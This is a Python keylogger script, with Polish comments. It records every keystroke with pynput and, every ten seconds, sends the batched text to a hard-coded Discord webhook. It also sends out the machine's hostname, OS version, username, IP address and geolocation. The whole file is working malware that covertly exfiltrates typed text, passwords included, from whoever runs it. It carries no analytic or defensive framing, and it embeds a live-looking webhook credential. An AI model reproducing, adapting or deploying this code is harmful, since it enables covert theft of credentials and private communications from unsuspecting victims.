import threading
import time
import datetime
import requests
import os
import sys
import platform
import socket
import geocoder
from pynput import keyboard
from datetime import datetime

# Konfiguracja
WEBHOOK_URL = "https://discord.com/api/webhooks/1360942792540684438/8GkVbhnI8fPO6c8yeYN59KLuNAvCem_-50Bef334UkPn_gMrYMA0DWd3RxyliUPq6R8L"
MAX_MESSAGE_LENGTH = 1900
SEND_INTERVAL = 10
MAX_ENTRIES_PER_MESSAGE = 50
RUN_DURATION = 300

# Globalne zmienne
log_lock = threading.Lock()
pending_events = []
backspace_count = 0
system_info_sent = False
MODIFIER_KEYS = {"ctrl_l", "ctrl_r", "alt_l", "alt_r", "alt_gr"}

def build_batch_text(batch):
    filtered = []
    for idx, (ev_type, val, ts) in enumerate(batch):
        if ev_type == "special" and val in MODIFIER_KEYS:
            has_quick_char = False
            for nxt_type, _, nxt_ts in batch[idx + 1:]:
                if nxt_ts - ts > 0.15:
                    break
                if nxt_type == "char":
                    has_quick_char = True
                    break
            if has_quick_char:
                continue
        filtered.append((ev_type, val, ts))

    out = []
    i = 0
    while i < len(filtered):
        ev_type, val, ts = filtered[i]
        if ev_type == "char":
            out.append(val)
            i += 1
        else:
            count = 1
            while i + count < len(filtered) and filtered[i + count] == ("special", val, filtered[i + count][2]):
                count += 1
            if count > 1:
                out.append(f"[{val}] (kliknięto {count} razy)")
            else:
                out.append(f"[{val}]")
            i += count
    return "".join(out)

def on_press(key):
    global backspace_count
    now = time.monotonic()
    with log_lock:
        try:
            ch = key.char
            if ch == "\b" or getattr(key, "vk", None) == 8:
                backspace_count += 1
                return
            if ch is None or (ord(ch) < 32 and ch not in ("\n", "\t")):
                return
            pending_events.append(("char", ch, now))
        except AttributeError:
            if key == keyboard.Key.space:
                pending_events.append(("char", " ", now))
            elif key == keyboard.Key.enter:
                pending_events.append(("char", "\n", now))
            elif key == keyboard.Key.backspace or getattr(key, "vk", None) == 8:
                backspace_count += 1
            elif key == keyboard.Key.tab:
                pending_events.append(("char", "\t", now))
            else:
                key_name = getattr(key, "name", None) or str(key)
                pending_events.append(("special", key_name, now))

def get_system_info():
    hostname = platform.node()
    os_version = platform.version()
    current_user = os.getlogin()
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        main_ip = s.getsockname()[0]
        s.close()
        geo = geocoder.ip(main_ip)
        location = geo.address if geo else "Unknown"
    except Exception as e:
        main_ip = "Unknown"
        location = "Unknown"
    return f"**🖥️ System Info:** Hostname: {hostname}, OS Version: {os_version}, Current User: {current_user}, IP Address: {main_ip}, Location: {location}"

def send_log():
    global pending_events, backspace_count, system_info_sent
    while True:
        time.sleep(SEND_INTERVAL)
        with log_lock:
            if not pending_events and backspace_count == 0:
                continue
            batch = pending_events[:MAX_ENTRIES_PER_MESSAGE]
            batch_len = len(batch)
            current_backspaces = backspace_count
            need_sys_info = not system_info_sent
        try:
            log_content = build_batch_text(batch)
            if current_backspaces > 0:
                suffix = f"\n__**[Key.backspace]**__ (kliknięto {current_backspaces} razy)"
                log_content = f"{log_content}{suffix}" if log_content else suffix.lstrip("\n")
            sent_at = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            full_payload_text = f"{log_content} {sent_at}".strip()
            if not full_payload_text:
                with log_lock:
                    del pending_events[:batch_len]
                    if backspace_count == current_backspaces:
                        backspace_count = 0
                continue
            chunks = [
                full_payload_text[i:i + MAX_MESSAGE_LENGTH]
                for i in range(0, len(full_payload_text), MAX_MESSAGE_LENGTH)
            ]
            all_sent = True
            for chunk in chunks:
                response = requests.post(WEBHOOK_URL, json={"content": chunk}, timeout=10)
                if response.status_code not in (200, 204):
                    print(f"Failed to send message: {response.status_code} - {response.text}")
                    all_sent = False
                    break
            sys_info_sent_now = False
            if all_sent and need_sys_info:
                system_info_text = get_system_info()
                sys_chunks = [
                    system_info_text[i:i + MAX_MESSAGE_LENGTH]
                    for i in range(0, len(system_info_text), MAX_MESSAGE_LENGTH)
                ]
                sys_all_sent = True
                for chunk in sys_chunks:
                    response = requests.post(WEBHOOK_URL, json={"content": chunk}, timeout=10)
                    if response.status_code not in (200, 204):
                        print(f"Failed to send system info: {response.status_code} - {response.text}")
                        sys_all_sent = False
                        break
                sys_info_sent_now = sys_all_sent
            if all_sent:
                with log_lock:
                    del pending_events[:batch_len]
                    if sys_info_sent_now:
                        system_info_sent = True
                    if backspace_count == current_backspaces:
                        backspace_count = 0
        except requests.exceptions.RequestException as e:
            print(f"Request failed: {e}")
        except Exception as e:
            print(f"An error occurred: {e}")

# Uruchomienie nasłuchiwania klawiatury i wysyłania logów
listener = keyboard.Listener(on_press=on_press)
listener.start()
send_log_thread = threading.Thread(target=send_log)
send_log_thread.start()

# Uruchomienie głównej pętli
try:
    while True:
        time.sleep(1)
except KeyboardInterrupt:
    listener.stop()
    send_log_thread.join()
